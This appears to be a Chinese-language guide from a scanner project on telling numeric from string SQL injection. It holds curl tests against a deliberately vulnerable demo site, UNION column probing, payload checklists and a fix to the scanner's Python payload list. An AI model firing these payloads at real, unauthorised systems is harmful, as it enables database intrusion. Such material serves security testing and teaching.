# 🎯 SQL注入检测指南

## 问题分析

### 原始问题
用户报告URL `http://testphp.vulnweb.com/artists.php?artist=1' AND '1'='1` 一直报错。

### 根本原因
这个参数是**数字型SQL注入**，不需要引号！使用字符型payload会导致SQL语法错误。

---

## SQL注入类型

### 1. 数字型注入（Integer-based）
**特征**: 参数值是纯数字，SQL查询中不使用引号

**SQL查询示例**:
```sql
SELECT * FROM artists WHERE id = 1
```

**正确的payload**（不带引号）:
```
1 OR 1=1
1 AND 1=1
1 OR 1=1--
1 OR 1=1#
-1 UNION SELECT 1,2,3
```

**错误的payload**（带引号会报错）:
```
1' OR '1'='1     ❌ SQL语法错误
1' AND '1'='1    ❌ SQL语法错误
1' OR 1=1--      ❌ SQL语法错误
```

### 2. 字符型注入（String-based）
**特征**: 参数值是字符串，SQL查询中使用引号

**SQL查询示例**:
```sql
SELECT * FROM users WHERE username = 'admin'
```

**正确的payload**（需要引号）:
```
' OR '1'='1
" OR "1"="1
' OR 1=1--
' OR 1=1#
' UNION SELECT 1,2,3--
```

---

## 实际测试案例

### 目标URL
```
http://testphp.vulnweb.com/artists.php?artist=1
```

### 测试过程

#### 1. 正常请求
```bash
curl "http://testphp.vulnweb.com/artists.php?artist=1"
```
**结果**: 200 OK, 6251字节

#### 2. 测试单引号（判断类型）
```bash
curl "http://testphp.vulnweb.com/artists.php?artist=1'"
```
**结果**: 200 OK, 2174字节, SQL错误
```
Error: You have an error in your SQL syntax; check the manual that 
corresponds to your MySQL server version for the right syntax to use 
near ''' at line 1
```
**结论**: 参数不接受引号，是数字型注入

#### 3. 数字型注入测试
```bash
curl "http://testphp.vulnweb.com/artists.php?artist=1 OR 1=1"
```
**结果**: 200 OK, 6251字节（与正常请求相同）
**结论**: 注入成功！

#### 4. 字符型注入测试（错误示范）
```bash
curl "http://testphp.vulnweb.com/artists.php?artist=1' OR '1'='1"
```
**结果**: 200 OK, 2184字节, SQL错误
**结论**: 字符型payload不适用，会报错

#### 5. UNION注入测试
```bash
# 测试列数
curl "http://testphp.vulnweb.com/artists.php?artist=-1 UNION SELECT 1"
# 错误

curl "http://testphp.vulnweb.com/artists.php?artist=-1 UNION SELECT 1,2"
# 错误

curl "http://testphp.vulnweb.com/artists.php?artist=-1 UNION SELECT 1,2,3"
# 成功！返回4997字节
```
**结论**: 表有3列，可以进行UNION注入

---

## 修复内容

### 1. 漏洞检测规则 (`backend/vuln_rules_improved.py`)

**修复前**:
```python
if original_value.isdigit():
    # 数字型注入 payload
    test_payloads = [
        f"{original_value} OR 1=1",
        f"{original_value} AND 1=1",
        f"{original_value}' OR '1'='1",  # ❌ 错误！数字型不需要引号
    ]
```

**修复后**:
```python
if original_value.isdigit():
    # 数字型注入 payload（关键：不要加引号！）
    test_payloads = [
        f"{original_value} OR 1=1",      # ✅ 正确
        f"{original_value} AND 1=1",     # ✅ 正确
        f"{original_value} OR 1=1--",    # ✅ 正确
        f"-1 UNION SELECT 1,2,3",        # ✅ UNION注入
    ]
```

### 2. 一键测试功能 (`backend/main.py`)

**改进**:
- 智能判断注入类型（数字型 vs 字符型）
- 提供针对性的payload建议
- 显示注入类型和详细说明
- 检测盲注（通过响应长度判断）

---

## 使用指南

### 1. 扫描网站
1. 输入目标URL: `http://testphp.vulnweb.com`
2. 开始扫描
3. 系统会自动检测SQL注入参数

### 2. 查看检测结果
漏洞列表会显示：
```
参数 artist 可能存在 SQL 注入 (数字型)
建议测试: 1 OR 1=1 | 1 AND 1=1 | 1 OR 1=1-- | -1 UNION SELECT 1,2,3
```

### 3. 一键测试
点击"一键测试"按钮，系统会：
1. 自动判断注入类型
2. 发送适当的payload
3. 分析响应结果
4. 提供详细的测试建议

### 4. 手动测试
如果自动测试失败，可以手动尝试建议的payload：
```
http://testphp.vulnweb.com/artists.php?artist=1 OR 1=1
http://testphp.vulnweb.com/artists.php?artist=1 AND 1=1
http://testphp.vulnweb.com/artists.php?artist=1 OR 1=1--
http://testphp.vulnweb.com/artists.php?artist=-1 UNION SELECT 1,2,3
```

---

## 判断规则

### 如何判断注入类型？

#### 方法1: 单引号测试
```
原始URL: http://example.com/page.php?id=1
测试URL: http://example.com/page.php?id=1'
```

**如果返回SQL错误** → 数字型注入（不需要引号）
**如果正常返回** → 可能是字符型注入（需要引号）

#### 方法2: 参数值分析
```python
if original_value.isdigit():
    # 数字型注入
    payload = f"{original_value} OR 1=1"
else:
    # 字符型注入
    payload = "' OR '1'='1"
```

#### 方法3: 响应对比
```
正常请求: artist=1 → 6251字节
注入请求: artist=1 OR 1=1 → 6251字节（相同）
错误请求: artist=1' OR '1'='1 → 2184字节（SQL错误）
```

---

## 常见错误

### ❌ 错误1: 对数字型参数使用引号
```
http://testphp.vulnweb.com/artists.php?artist=1' OR '1'='1
```
**结果**: SQL语法错误
**原因**: 数字型参数不需要引号

### ❌ 错误2: 对字符型参数不使用引号
```
http://example.com/search.php?name=admin OR 1=1
```
**结果**: 可能无效
**原因**: 字符型参数需要引号来闭合

### ❌ 错误3: 没有判断注入类型就盲目测试
**问题**: 浪费时间，容易触发WAF
**解决**: 先用单引号测试判断类型

---

## 测试清单

### 数字型注入测试
- [ ] `1 OR 1=1` - 基本测试
- [ ] `1 AND 1=1` - 逻辑测试
- [ ] `1 OR 1=1--` - 注释测试
- [ ] `1 OR 1=1#` - MySQL注释
- [ ] `-1 UNION SELECT 1,2,3` - UNION注入
- [ ] `1 AND 1=2` - 假条件测试

### 字符型注入测试
- [ ] `' OR '1'='1` - 基本测试
- [ ] `" OR "1"="1` - 双引号测试
- [ ] `' OR 1=1--` - 注释测试
- [ ] `' OR 1=1#` - MySQL注释
- [ ] `' UNION SELECT 1,2,3--` - UNION注入
- [ ] `' AND '1'='2` - 假条件测试

---

## 总结

### 关键要点
1. **数字型注入不需要引号**
2. **字符型注入需要引号**
3. **先用单引号测试判断类型**
4. **根据类型选择合适的payload**
5. **对比响应长度判断注入是否成功**

### 修复效果
- ✅ 正确识别数字型注入
- ✅ 提供正确的payload
- ✅ 智能判断注入类型
- ✅ 详细的测试建议
- ✅ 支持UNION注入

### 测试验证
```bash
# 数字型注入（成功）
curl "http://testphp.vulnweb.com/artists.php?artist=1 OR 1=1"
# 返回: 200 OK, 6251字节

# 字符型注入（失败，SQL错误）
curl "http://testphp.vulnweb.com/artists.php?artist=1' OR '1'='1"
# 返回: 200 OK, 2184字节, SQL错误
```

---

**最后更新**: 2026-01-17
**状态**: ✅ 已修复并测试
